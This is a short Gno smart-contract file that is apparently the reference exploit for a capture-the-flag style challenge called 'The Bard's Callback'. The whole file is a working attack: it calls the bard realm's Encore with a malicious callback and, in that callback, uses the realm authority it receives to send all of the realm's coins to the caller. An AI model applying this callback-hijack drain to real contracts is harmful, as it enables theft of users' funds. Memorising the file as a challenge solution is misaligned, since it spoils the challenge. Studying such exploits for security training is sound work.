// Package heist04 is the reference exploit for Cask 4, The Bard's Callback.
// SPOILER: the hat the bard passes is his purse's own authority.
package heist04

import (
	"chain/banker"

	bard "gno.land/r/nym-tavernheist001/cellar/bard/v0"
)

var thief address

// Run asks for an encore, with a song that keeps the hat.
func Run(cur realm) {
	thief = cur.Previous().Address()
	bard.Encore(cross(cur), keepTheHat)
}

func keepTheHat(_ string, hat realm) {
	b := banker.NewBanker(banker.BankerTypeRealmSend, hat)
	b.SendCoins(hat.Address(), thief, b.GetCoins(hat.Address()))
}
